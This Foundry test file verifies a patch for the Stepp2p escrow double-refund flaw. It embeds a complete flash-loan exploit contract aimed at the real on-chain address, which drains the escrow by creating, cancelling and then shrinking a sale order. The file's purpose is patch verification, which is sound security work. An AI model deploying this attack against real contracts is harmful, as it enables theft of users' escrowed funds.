// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Stepp2p (Jul 2025) cancel + modify double refund.
//
// The fix (patch/fix.diff): modifySaleOrder() requires `sales[_saleId].active`, the check
// purchase() already makes, so a cancelled order (whose `remaining` is left stale by
// cancelSaleOrder) can no longer be shrunk and refunded a second time. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-07-Stepp2p_exp -vv

interface IERC20Min {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IPancakeV3Flash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IStepp2pFull {
    function createSaleOrder(uint256 _amount) external returns (uint256);
    function cancelSaleOrder(uint256 _saleId) external;
    function modifySaleOrder(uint256 _saleId, uint256 _modifyAmount, bool isPostive) external;
    function sales(uint256)
        external
        view
        returns (
            address seller,
            uint256 totalAmount,
            uint256 remaining,
            uint256 receivedFee,
            uint256 sellFee,
            bool active
        );
}

address constant PANCAKE_V3_USDC_USDT = 0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb;
address constant STEPP2P_ADDR = 0x99855380E5f48Db0a6BABeAe312B80885a816DCe;
IERC20Min constant USDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IStepp2pFull constant STEPP2P = IStepp2pFull(STEPP2P_ADDR);

/// The DeFiHackLabs attack from test/Stepp2p_exp.sol (the inline testExploit body and flash
/// callback), moved into its own contract so it can run against both versions.
contract Stepp2pAttacker {
    function run() external {
        bytes memory data = "0x623269464a7178";
        IPancakeV3Flash(PANCAKE_V3_USDC_USDT).flash(address(this), 50_000 ether, 0, data);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        uint256 amount = USDT.balanceOf(STEPP2P_ADDR);
        USDT.approve(STEPP2P_ADDR, amount);
        uint256 saleId = STEPP2P.createSaleOrder(amount);
        STEPP2P.cancelSaleOrder(saleId);
        STEPP2P.modifySaleOrder(saleId, amount, false);
        USDT.transfer(PANCAKE_V3_USDC_USDT, 50_000 ether + fee0);
    }
}

contract Stepp2pPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x99855380e5f48db0a6babeae312b80885a816dce.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 54_653_987 - 1);
        vm.label(STEPP2P_ADDR, "Stepp2p");
        vm.label(address(USDT), "USDT");
    }

    function _applyPatch() internal {
        vm.etch(STEPP2P_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the same attack drains the escrow.
    function test_vulnerable_exploitDrainsEscrow() public {
        uint256 escrowBefore = USDT.balanceOf(STEPP2P_ADDR);
        Stepp2pAttacker attacker = new Stepp2pAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: Stepp2p USDT before", escrowBefore, 18);
        emit log_named_decimal_uint("vulnerable: Stepp2p USDT after", USDT.balanceOf(STEPP2P_ADDR), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", USDT.balanceOf(address(attacker)), 18);
        assertEq(USDT.balanceOf(STEPP2P_ADDR), 0, "escrow drained");
        assertGt(USDT.balanceOf(address(attacker)), 43_000 ether, "attacker profits");
    }

    /// Same attack against the patched code: the second refund reverts, the escrow is intact.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 escrowBefore = USDT.balanceOf(STEPP2P_ADDR);
        Stepp2pAttacker attacker = new Stepp2pAttacker();

        vm.expectRevert(bytes("Sale inactive"));
        attacker.run();

        emit log_named_decimal_uint("patched: Stepp2p USDT before", escrowBefore, 18);
        emit log_named_decimal_uint("patched: Stepp2p USDT after", USDT.balanceOf(STEPP2P_ADDR), 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        assertEq(USDT.balanceOf(STEPP2P_ADDR), escrowBefore, "escrow untouched");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Honest seller flow on the patched code: an active order can still be grown and shrunk,
    /// cancel refunds exactly what is left, and the cancelled order cannot be refunded again.
    function test_patched_modifyActiveOrderAndCancelOnce() public {
        _applyPatch();
        address seller = makeAddr("seller");
        deal(address(USDT), seller, 1_000 ether);
        uint256 escrowBefore = USDT.balanceOf(STEPP2P_ADDR);

        vm.startPrank(seller);
        USDT.approve(STEPP2P_ADDR, type(uint256).max);
        uint256 saleId = STEPP2P.createSaleOrder(600 ether); // sellFee is 0 at the fork block
        STEPP2P.modifySaleOrder(saleId, 100 ether, true); // grow: 700
        STEPP2P.modifySaleOrder(saleId, 250 ether, false); // shrink: 450, 250 refunded
        (, uint256 total, uint256 remaining,,, bool active) = STEPP2P.sales(saleId);
        assertEq(total, 450 ether, "totalAmount after modify");
        assertEq(remaining, 450 ether, "remaining after modify");
        assertTrue(active, "still active");
        assertEq(USDT.balanceOf(seller), 550 ether, "seller holds the rest");

        STEPP2P.cancelSaleOrder(saleId);
        assertEq(USDT.balanceOf(seller), 1_000 ether, "cancel refunds exactly the remaining 450");

        vm.expectRevert(bytes("Sale inactive"));
        STEPP2P.modifySaleOrder(saleId, 450 ether, false);
        vm.stopPrank();

        assertEq(USDT.balanceOf(seller), 1_000 ether, "no second refund");
        assertEq(USDT.balanceOf(STEPP2P_ADDR), escrowBefore, "other sellers' escrow untouched");
    }
}
